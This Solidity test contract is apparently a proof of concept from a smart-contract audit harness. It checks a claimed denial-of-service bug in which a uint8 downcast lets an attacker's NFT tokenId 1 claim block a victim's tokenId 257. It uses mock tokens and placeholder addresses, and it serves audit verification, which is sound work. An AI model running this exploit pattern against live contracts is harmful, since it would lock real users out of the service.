// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L06_r3 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xA11CE);
    address victim = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("dos_blocked", 1);
        _attacker(attacker);
        _victim(victim);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(victim, 257);

        // Attacker claims low tokenId 1 -> sets nftTokenIdMap[1] = Pickup
        vm.prank(attacker);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "prop", address(0), "url", 1);

        // Victim attempts tokenId 257. Claim: uint8 downcast makes 257 collide with slot 1
        // (Pickup) and revert. Assert the DoS actually occurs.
        vm.prank(victim);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithNFT.selector,
                bytes32(uint256(2)),
                "prop",
                address(0),
                "url",
                257
            )
        );
        assertFalse(ok, "no downcast: victim succeeded, claim false");
    }
}
